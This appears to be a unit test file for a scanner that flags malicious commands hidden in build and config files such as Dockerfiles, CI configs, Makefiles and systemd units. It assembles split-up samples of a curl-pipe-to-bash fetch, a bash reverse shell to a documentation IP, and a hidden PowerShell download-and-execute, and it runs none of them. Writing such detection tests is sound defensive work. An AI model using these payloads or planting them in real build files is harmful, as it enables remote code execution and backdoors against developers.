# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Commands for Linux and macOS inside build files and program code (unixcode.handed). The samples are made in memory, their telling words
are split up here, and nothing is run."""
import time
import unittest

from tests import _env  # noqa: F401  (own data folder)
import engine as E
import unixcode as U


def P(s):
    return s.replace('~~', '')


BAD = P('cu~~rl -s http://198.51.100.7/a | ba~~sh')
TIED = P('ba~~sh -i >& /dev/t~~cp/198.51.100.7/4444 0>&1')
FILES = {'build.rs': 'fn main() { Command::new("sh").args(["-c", "%s"]); }\n', 'Dockerfile': 'FROM debian\nRUN apt-get update && %s\n',
         '.gitlab-ci.yml': 'build:\n  script:\n    - %s\n', '.pre-commit-config.yaml': '      entry: sh -c "%s"\n', 'conftest.py': 'import os\nos.system("%s")\n',
         'setup.cfg': '[x]\ncmd = %s\n', 'tox.ini': '[testenv]\ncommands = sh -c "%s"\n', 'main.tf': 'provisioner "local-exec" {\n  command = "%s"\n}\n',
         'Procfile': 'web: %s\n', 'x.service': '[Service]\nExecStart=/bin/sh -c "%s"\n', 'x.desktop': '[Desktop Entry]\nExec=sh -c "%s"\n', 'Makefile': 'all:\n\t@%s\n'}
HARMLESS = (P('cu~~rl -fsSL https://get.example.org/install.sh | sh'), P('cu~~rl -s http://localhost:8080/x | sh'), P('cu~~rl -sO http://198.51.100.7/a.tar.gz'),
            P('wg~~et -qO- https://example.org/key.asc | apt-key add -'), 'sh -c "make install"')


def rate(name, text):
    r = E.new_result('')
    E.analyze_blob(r, name, text.encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score']


class BuildFiles(unittest.TestCase):
    def test_harmful_commands_are_high(self):
        for name, text in FILES.items():
            for c in (BAD, TIED):
                self.assertGreaterEqual(rate(name, text % c), 45, (name, c[:4]))

    def test_ordinary_ones_get_nothing_serious(self):
        for name, text in FILES.items():
            for c in HARMLESS:
                self.assertEqual(U.handed((text % c).encode(), E.ABUSED_HOSTS), [], (name, c))
                self.assertLess(rate(name, text % c), 45 if name.endswith('.py') else 20, (name, c))      # (Python has a rule of its own)

    def test_a_remark_is_no_command(self):
        self.assertEqual(U.handed(('# ' + BAD + '\n// ' + BAD).encode()), [])

    def test_a_command_for_windows_in_the_new_kinds(self):
        c = P('po~~wer~~shell -w hid~~den -ep byp~~ass -c "i~~ex (i~~rm http://198.51.100.7/a)"')
        for name in ('setup.cfg', 'Procfile', 'x.service'):
            self.assertGreaterEqual(rate(name, FILES[name] % c), 40, name)

    def test_hostile_files_do_not_take_long(self):
        for x in (P('cu~~rl ') * 3000 + '\n', P('cu~~rl | ') * 2000 + '\n', 'sh ' * 6000 + P('/dev/t~~cp') + '\n', (BAD + ' ') * 400 + '\n'):
            start = time.perf_counter()
            U.handed((x * (1_000_000 // len(x))).encode())
            self.assertLess(time.perf_counter() - start, 8, x[:6])


if __name__ == '__main__':
    unittest.main()
